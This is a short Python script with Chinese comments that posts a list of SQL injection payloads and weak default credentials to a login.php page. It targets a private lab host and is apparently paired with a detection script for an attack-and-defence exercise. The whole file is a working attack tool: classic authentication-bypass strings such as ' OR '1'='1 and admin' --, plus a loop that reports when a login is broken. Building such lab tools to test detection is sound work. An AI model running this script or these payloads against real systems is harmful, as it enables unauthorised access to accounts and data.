#!/usr/bin/env python3
"""sql_atk.py - SQL injection 測試工具（對 login.php 試多組 payload）。

usage: sql_atk.py [target_url] [--delay 0.5]
       sql_atk.py http://192.168.20.10/login.php
預設目標為 LAMP 測試的 web1。搭配 scripts/monitor/sql_def.py 可觀察偵測/封鎖效果。
"""
import argparse
import sys
import time

import requests

DEFAULT_URL = "http://192.168.20.10/login.php"

PAYLOADS = [
    ("admin", "123456"),
    ("admin", "password"),
    ("test", "test"),
    ("admin'", "123"),
    ("admin' --", "123"),
    ("admin", "' OR '1'='1"),
    ("admin' OR '1'='1' --", "1"),
    ("admin' OR 1=1 --", "1"),
]


def run_attack(target_url: str, delay: float) -> bool:
    print(f"開始對 {target_url} 進行 SQL Injection 測試...")
    for i, (user, pwd) in enumerate(PAYLOADS):
        print(f"\n[Try {i + 1}] Testing User: {user}, Pass: {pwd}")
        try:
            response = requests.post(target_url, data={"username": user, "password": pwd}, timeout=2)
            if "Login Successful" in response.text:
                print("[SUCCESS] 目標已攻破")
                print(f"有效 Payload -> User: {user}, Pass: {pwd}")
                return True
            elif "Login Failed" in response.text:
                print("[FAILED] 登入失敗")
            elif "Connection failed" in response.text:
                print("[ERROR] 資料庫連線錯誤")
            else:
                print(f"[UNKNOWN] 未知回應 (Code: {response.status_code})")
        except requests.exceptions.RequestException as e:
            print(f"[NETWORK ERROR] 連線中斷或被封鎖: {e}")
            return False
        time.sleep(delay)

    print("\n所有 Payload 測試完畢，未成功攻破。")
    return False


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("target_url", nargs="?", default=DEFAULT_URL, help=f"目標登入頁 (預設 {DEFAULT_URL})")
    p.add_argument("--delay", type=float, default=0.5, help="每次請求間隔秒數")
    args = p.parse_args()
    sys.exit(0 if run_attack(args.target_url, args.delay) else 1)
